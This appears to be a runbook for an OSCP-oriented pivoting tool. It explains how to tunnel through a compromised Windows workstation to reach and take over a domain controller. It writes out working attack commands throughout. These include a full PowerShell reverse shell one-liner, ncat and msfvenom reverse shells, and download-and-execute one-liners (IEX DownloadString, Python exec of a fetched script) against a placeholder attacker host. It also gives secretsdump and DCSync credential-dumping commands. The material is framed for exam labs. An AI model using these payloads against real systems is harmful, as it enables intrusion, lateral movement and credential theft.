# OSCP Pivot Runbook — `pivot.py` + `pivot.ps1`

A single pivot tool for both forward access (reach INTO the DC) and reverse
shells (receive shells FROM the DC). No driver, no admin, no deps — pure
Python 3 stdlib or PowerShell. Both agents speak the same protocol to the
same Kali-side server.

---

## 1. Topology — What IPs Are We Talking About?

```
[KALI]  10.10.14.5    ← YOUR machine (the VPN IP OffSec assigns)
         ^ you type commands here, run nmap here, etc.

  ┌──────┘ reverse tunnel (agent dials out)
  ▼
[WS01]  10.10.10.10   ← first Windows foothold = the PIVOT
         ^ you have a shell on this (via RDP / winrm / psexec)
         ^ it can reach the internal network

  │
  ▼
[DC01]  10.10.10.1    ← domain controller (internal-only)
         ^ your Kali CANNOT reach this directly
```

- **`<KALI_IP>`** = your Kali VPN IP (what OffSec assigns you). In the diagram
  above it's `10.10.14.5`. Replace this with your actual VPN IP.
- **`<PIVOT_IP>`** = the first machine you compromise. It has a network path to
  the DC that Kali doesn't. In the diagram it's `10.10.10.10` (WS01).
- **`<DC_IP>`** = whatever your pivot's `ipconfig /arp -a /netstat` reveals.
  In the diagram it's `10.10.10.1`. Often 172.16.x.x or similar. Enumerate it.

---

## 2. Forward Access (reach INTO the DC from Kali)

This is what Ligolo's TUN device does — but through SOCKS5 + proxychains.

### Step 1 — Kali: start the server

```bash
python3 pivot.py server --port 9001 --socks-port 1080
```

This waits for the agent to call back. Once connected, it exposes SOCKS5 on
`127.0.0.1:1080`.

### Step 2 — Pivot: run the agent

**If the pivot has Python 3 (Windows/Linux):**
```bash
python3 pivot.py agent --connect <KALI_IP>:9001
```

**If the pivot is Windows WITHOUT Python (PowerShell only):**
```powershell
powershell -ep bypass -File pivot.ps1 -Server <KALI_IP> -Port 9001
```

### Step 3 — Kali: use the tunnel

Add to `/etc/proxychains4.conf` (last line):
```
socks5  127.0.0.1  1080
```

Then run tools:

```bash
# nmap (must use -sT, not -sS — SOCKS5 can't do SYN scans)
proxychains4 nmap -sT -Pn -p 445,3389,5985 <DC_IP>

# crackmapexec (works over SOCKS)
proxychains4 nxc smb <DC_IP> -u admin -p pass

# curl (doesn't need proxychains — native SOCKS support)
curl --socks5-hostname 127.0.0.1:1080 http://<DC_IP>/

# impacket-secretsdump (often works through proxychains)
proxychains4 impacket-secretsdump domain/admin:pass@<DC_IP>

# evil-winrm
proxychains4 evil-winrm -i <DC_IP> -u admin -p pass
```

### ⚠️ The "native access" question (proxychains vs Ligolo)

Ligolo gives you a TUN device, so tools run **natively** — no proxychains.
My tool gives **SOCKS5**, so you need `proxychains4`.

**When proxychains works fine:**
- nmap -sT ✅
- curl / wget (native --socks5-hostname, no proxychains needed)
- evil-winrm ✅
- impacket-secretsdump ✅ (often)
- impacket-kerberoast ✅
- rpcclient ✅

**When proxychains can struggle:**
- impacket-psexec (raw socket handling — sometimes breaks)
- BloodHound/SharpHound collector (needs real network, not SOCKS)
- Kerberos over UDP (KDC does UDP 88; SOCKS5 is TCP-only)
- certipy (raw socket)

**Workaround:** If a tool breaks under proxychains, forward just its port
through SSH `-L` / plink `-R` / chisel — not the whole tunnel.

**Quick SSH native forward for impacket:**
```bash
# From Kali — forward localhost:445 → DC:445 through a Linux pivot
ssh -L 445:<DC_IP>:445 user@pivot
# Then run impacket against localhost (it reaches DC through the tunnel)
impacket-secretsdump domain/admin:pass@127.0.0.1
```

For a **Windows pivot** without SSH, use the reverse port-forward feature
(section 3) for individual services, or just use proxychains — it works for
most exam tasks.

---

## 3. Interactive Shell with Upload/Download (evil-winrm style)

Use `pivot.py shell` instead of `nc -lvnp 4444` to get a reverse shell WITH
evil-winrm-style file transfer built in.

### Commands inside the shell

| Command | What it does |
|---|---|
| `upload <local_file> [remote_path]` | Upload a file from Kali to target. Default remote: `C:\Windows\Temp\<basename>` |
| `download <remote_file> [local_path]` | Download a file from target to Kali. Default local: `./<basename>` |
| `exit` / `quit` | Close the session |
| Anything else | Sent to the remote shell verbatim |

### Setup

Instead of `nc -lvnp 4444`:
```bash
python3 pivot.py shell --listen 4444
```

Then the agent and DC setup is identical to the reverse port-forward flow
above. Once the shell connects, you get a prompt and can do:

```
upload /usr/share/windows-binaries/nc.exe C:\Temp\nc.exe
[*] uploading /usr/share/windows-binaries/nc.exe (47104 bytes) -> C:\Temp\nc.exe
[+] upload complete

download C:\Users\Admin\Desktop\proof.txt
[*] downloading C:\Users\Admin\Desktop\proof.txt -> ./proof.txt
[+] download complete: ./proof.txt (42 bytes)
```

**How it works:** `upload` base64-encodes the file, sends a PowerShell
one-liner through the reverse shell to decode and write it. `download` sends
a PowerShell command to read+base64 the file, then decodes it on Kali.
Chunked for files >8KB to avoid command-length limits.

---

## 4. Reverse Port-Forward (receive shells FROM the DC)

The DC cannot reach your Kali directly. But it CAN reach the pivot (WS01).
So: DC connects to WS01 → WS01 relays through the tunnel → lands in your nc.

### Step 1 — Kali: start nc + pivot server

```bash
# Terminal 1: nc listener (where the DC shell will land)
nc -lvnp 4444

# Terminal 2: pivot server
python3 pivot.py server --port 9001 --socks-port 1080
```

### Step 2 — Pivot: agent with --revport

```bash
# Python pivot (Linux/Windows with Python):
python3 pivot.py agent --connect <KALI_IP>:9001 --revport 4444

# Or with port mapping (if port 4444 is already in use on Kali):
python3 pivot.py agent --connect <KALI_IP>:9001 --revport 4444:4445
#                                    agent listens :4444  →  server connects to localhost:4445
```

This makes the agent **listen on 0.0.0.0:4444** on the pivot. Any connection
to the pivot's port 4444 is tunneled back to Kali's localhost:4444.

### Step 3 — DC: send the reverse shell

On the DC (via psexec / winrm / RDP / whatever shell you got on it):

```powershell
# PowerShell reverse shell → connects to <PIVOT_IP>:4444
powershell -ep bypass -c "$c=New-Object Net.Sockets.TCPClient('<PIVOT_IP>',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -gt 0){;$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String );$sb2=$sb + 'PS ' + (pwd).Path + '> ';$sbt=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()};$c.Close()"

# Or ncat (if you uploaded it):
ncat.exe <PIVOT_IP> 4444 -e cmd.exe

# Or msfvenom (nc-based):
# On Kali: msfvenom -p windows/x64/shell_reverse_tcp LHOST=<PIVOT_IP> LPORT=4444 -f exe -o rev.exe
# Then on DC: run rev.exe (it connects to pivot:4444 → lands on Kali:4444)
```

The shell arrives on **your Kali nc**. You type commands in nc, they go
through the tunnel to the DC, output comes back.

### Verifying it works

On Kali nc you should see:
```
listening on [any] 4444 ...
connect to [127.0.0.1] from localhost 54321
Microsoft Windows [Version 10.0.20348.169]
C:\Users\Administrator>
```

---

## 5. File Transfer Through the Tunnel

You need to upload tools to the DC through the pivot.

### Method A — Python HTTP server (forward tunnel)

Kali: serve files on localhost:8080
```bash
cd /opt/tools
python3 -m http.server 8080
```

DC: download through the SOCKS tunnel
```bash
# DC can't reach Kali directly. But through the SOCKS tunnel:
# On Kali, run curl through SOCKS to hit the server
# OR: set up a port-forward

# Simpler: host files on the PIVOT instead
# On the pivot (where you have a shell):
python3 -m http.server 8080
# On DC:
certutil -urlcache -f http://<PIVOT_IP>:8080/SharpHound.exe C:\Temp\SharpHound.exe
```

### Method B — Upload files to DC using the pivot shell

Since you have a shell on the pivot (WS01), and the DC can reach WS01:

```bash
# 1. Upload file to the pivot (via certutil / wget / SMB / whatever)
# 2. From pivot shell, copy to DC:
copy \\<DC_IP>\C$\Temp\SharpHound.exe C:\Temp\   # if you have admin on DC
# or via psexec / wmic
```

### Method C — Through the reverse tunnel

Since the reverse tunnel is bidirectional (TCP), you can upload files through
it the same way you run commands:

```bash
# On Kali, encode a file as base64
base64 -w0 SharpHound.exe > /tmp/sh.b64

# On Kali nc (where you have the DC reverse shell):
echo "<paste sh.b64 here>" > C:\Temp\sh.b64
certutil -decode C:\Temp\sh.b64 C:\Temp\SharpHound.exe
```

---

## 6. All-Windows Chain — Complete Walkthrough

Here's a full exam scenario with **no Linux pivot**, only Windows hosts.

### Phase 1 — Compromise the pivot (WS01)

You get a shell on WS01 through normal means (RDP creds, psexec, winrm,
public-facing app RCE, etc.).

### Phase 2 — Start the tunnel

**On Kali:**
```bash
python3 pivot.py server --port 9001 --socks-port 1080
# Keep this terminal open
```

**On WS01 (from your existing shell):**

If Python 3 is on WS01:
```powershell
# If you can upload files:
python3.exe C:\Temp\pivot.py agent --connect <KALI_IP>:9001

# If you can only paste (one-liner, serves from Kali's HTTP):
powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://<KALI_IP>:8000/pivot.py')"
```

If NO Python on WS01 (PowerShell-only agent):
```powershell
# Upload pivot.ps1 to WS01, then:
powershell -ep bypass -File C:\Temp\pivot.ps1 -Server <KALI_IP> -Port 9001
```

### Phase 3 — Enumerate the internal net through SOCKS

```bash
# In a second Kali terminal:
proxychains4 nmap -sT -Pn -p 445,3389,5985,88,135 10.10.10.0/24
proxychains4 nxc ldap <DC_IP> -u user -p pass
```

### Phase 4 — Get a shell ON the DC

**Option A — Using proxychains (psexec / winrm / wmiexec):**
```bash
proxychains4 impacket-psexec domain/admin:pass@<DC_IP>
```

**Option B — If psexec breaks under proxychains, use the reverse shell relay:**

```bash
# Terminal 1: nc listener on Kali
nc -lvnp 4444

# Terminal 2: restart agent with reverse port-forward
# (if agent already running, kill it and restart)
python3 pivot.py agent --connect <KALI_IP>:9001 --revport 4444

# Terminal 3: use proxychains to send a reverse shell payload to DC
# Upload nc.exe or a reverse shell payload through the pivot first, then:
proxychains4 impacket-psexec domain/admin:pass@<DC_IP> 'cmd /c C:\Temp\nc.exe <PIVOT_IP> 4444 -e cmd.exe'
# The shell arrives on Terminal 1's nc
```

### Phase 5 — Dump creds / DCSync

Through the SOCKS tunnel:
```bash
proxychains4 impacket-secretsdump domain/admin:pass@<DC_IP>
# or
proxychains4 impacket-dcsync domain/administrator@<DC_IP>
```

---

## 7. Quick Reference — All Commands

### Forward SOCKS (reach internal hosts from Kali)

| Where | Command |
|---|---|
| Kali | `python3 pivot.py server --port 9001 --socks-port 1080` |
| Linux pivot | `python3 pivot.py agent --connect <KALI_IP>:9001` |
| Windows pivot (Python) | `python3.exe pivot.py agent --connect <KALI_IP>:9001` |
| Windows pivot (PS only) | `powershell -ep bypass -f pivot.ps1 -Server <KALI_IP> -Port 9001` |
| Kali usage | `proxychains4 nmap -sT -Pn -p 445 <DC_IP>` |

### Interactive shell with upload/download (evil-winrm style)

| Where | Command |
|---|---|
| Kali (shell catcher) | `python3 pivot.py shell --listen 4444` |
| Kali (server) | `python3 pivot.py server --port 9001 --socks-port 1080` |
| Pivot (agent + revport) | `python3 pivot.py agent --connect <KALI_IP>:9001 --revport 4444` |
| Inside shell | `upload /usr/share/nc.exe` → file lands on target |
| Inside shell | `download C:\Users\Admin\Desktop\proof.txt` → file lands on Kali |
| DC (reverse shell) | `ncat.exe PIVOT_IP 4444 -e cmd.exe` |

### Reverse port-forward (receive shells FROM internal hosts, raw nc style)

| Where | Command |
|---|---|
| Kali (shell catcher) | `nc -lvnp 4444` |
| Kali (server) | `python3 pivot.py server --port 9001 --socks-port 1080` |
| Pivot (agent + revport) | `python3 pivot.py agent --connect <KALI_IP>:9001 --revport 4444` |
| DC (reverse shell) | `ncat.exe PIVOT_IP 4444 -e cmd.exe` |

### Exam-day no-file-deploy one-liner

Serve `pivot.py` from Kali with `python3 -m http.server 8000`, then on the
pivot paste:

```bash
# Linux pivot:
python3 -c 'import urllib.request,sys;exec(urllib.request.urlopen("http://<KALI_IP>:8000/pivot.py").read());sys.argv=["pivot.py","agent","--connect","<KALI_IP>:9001"];main()'

# Windows pivot (PowerShell, no Python):
powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://<KALI_IP>:8000/pivot.ps1');Start-Agent -Server <KALI_IP> -Port 9001"
```

---

## 8. Troubleshooting

| Symptom | Fix |
|---|---|
| Agent "connection refused" | Wrong Kali IP/port. Double-check `--connect HOST:PORT`. |
| Server shows no `[+] agent connected` | Firewall on Kali? Check `ss -tlnp \| grep 9001`. |
| proxychains hangs | nmap needs `-sT` (not `-sS`). Verify `/etc/proxychains4.conf` ends with `socks5 127.0.0.1 1080`. |
| Reverse shell doesn't land | DC connects to the **pivot IP** (`<PIVOT_IP>`), not Kali IP. |
| Agent won't start ("port in use") | Something already on that port. Change `--revport` to a different port. |
| Slow nmap through SOCKS | `-sT` is slower than `-sS`. Use `--min-rate 500` to speed up. |

---

## 9. Files

| File | Purpose |
|---|---|
| `pivot.py` | Python agent + server (Linux / Windows / macOS) |
| `pivot.ps1` | PowerShell agent (Windows-only, forward SOCKS) |
| `RUNBOOK.md` | This runbook |
| `demo/lab.sh` | Reproducible double-pivot Docker lab |
| `demo/pivotcheck.py` | Verifies tunnels reach each network hop |

---

*By [@Alh1nai](https://github.com/Alh1nai) — MIT licensed.*
